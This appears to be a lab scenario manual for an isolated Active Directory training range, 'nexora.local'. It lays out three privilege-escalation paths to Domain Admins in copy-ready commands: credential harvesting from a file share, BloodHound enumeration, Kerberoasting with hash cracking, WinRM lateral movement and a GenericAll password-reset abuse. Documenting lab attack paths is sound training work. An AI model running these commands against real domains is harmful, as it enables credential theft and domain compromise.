# Nexora Systems — Attack Scenario Manual (Paths A, B, and C)

> **Authorization Boundary:** Execute ONLY inside the isolated `nexora.local` lab network (`10.10.20.0/24`, no internet route). Restore `clean-baseline` between every path and validate each path **at least twice**.

---

## Path A (Intermediate) — Credential Exposure & Privilege Chaining

**Foothold:** `hr.ananya@nexora.local` · **Objective:** `Domain Admins`  
**MITRE ATT&CK:** `T1087` → `T1069` → `T1552` → `T1078` → `T1021`

1. **Recon & Share Discovery:**
   ```bash
   netexec smb 10.10.20.10 -u hr.ananya -p 'NexoraLab#2026!' --shares
   smbclient //10.10.20.10/Deploy$ -U 'NEXORA\hr.ananya%NexoraLab#2026!' -c 'ls; get deploy.config'
   ```
2. **Evidence to capture:** screenshot + terminal output showing `SERVICE_USER=NEXORA\svc_deploy` and plaintext password.
3. **Authenticate & Enumerate Privileges:**
   ```bash
   bloodhound-python -u svc_deploy -p 'DeployN3xora!99' -d nexora.local -ns 10.10.20.10 -c All
   evil-winrm -i 10.10.20.20 -u svc_deploy -p 'DeployN3xora!99'
   ```
4. **Escalate:** Verify `svc_deploy` ∈ `Server Operators` → admin access on `SRV-APP01` (unconstrained delegation) → domain-level objective.
5. **Reset:** `.\scripts\03-Snapshot-And-Reset.ps1 -Action restore -SnapshotName clean-baseline`

---

## Path B (Advanced) — Kerberoasting & Lateral Movement

**Foothold:** `hr.ananya@nexora.local` · **Objective:** `Domain Admins`  
**MITRE ATT&CK:** `T1087` → `T1069` → `T1558.003` → `T1078` → `T1021`

1. **Request Kerberoastable TGS Tickets:**
   ```bash
   impacket-GetUserSPNs nexora.local/hr.ananya:'NexoraLab#2026!' -dc-ip 10.10.20.10 -request -outputfile svc_tgs.hashes
   ```
2. **Offline Crack (Lab-Only Dictionary):**
   ```bash
   hashcat -m 13100 svc_tgs.hashes /usr/share/wordlists/rockyou.txt --force
   # Expected lab password: svc_sql / Summer2024!
   ```
3. **Lateral Movement to `SRV-APP01`:**
   ```bash
   netexec winrm 10.10.20.20 -u svc_sql -p 'Summer2024!'
   evil-winrm -i 10.10.20.20 -u svc_sql -p 'Summer2024!'
   ```
4. **Evidence to capture:** TGS hash file, cracked hashcat output, WinRM session on `SRV-APP01`, BloodHound shortest path screenshot.
5. **Reset:** Restore `clean-baseline`.

---

## Path C (Expert) — Active Directory ACL Abuse (`GenericAll`)

**Foothold:** `it.priya@nexora.local` (member of `Helpdesk`) · **Objective:** `Domain Admins`  
**MITRE ATT&CK:** `T1087` → `T1069` → `T1098` → `T1078` → `T1021`

1. **Enumerate ACLs with BloodHound:**
   ```bash
   bloodhound-python -u it.priya -p 'NexoraLab#2026!' -d nexora.local -ns 10.10.20.10 -c All
   ```
   Verify edge: `HELPDESK@NEXORA.LOCAL --[GenericAll]--> adm_srvops@nexora.local`.
2. **Abuse Delegated `GenericAll` (Password Reset in Lab):**
   ```bash
   bloodyAD -d nexora.local -u it.priya -p 'NexoraLab#2026!' --host 10.10.20.10 set password adm_srvops 'LabReset#2026!'
   ```
3. **Verify Escalated Access:**
   ```bash
   evil-winrm -i 10.10.20.20 -u adm_srvops -p 'LabReset#2026!'
   ```
4. **Evidence to capture:** BloodHound ACL graph showing `GenericAll`, `bloodyAD` output, elevated session timestamped log.
5. **Reset:** Restore `clean-baseline` and confirm `adm_srvops` original state.
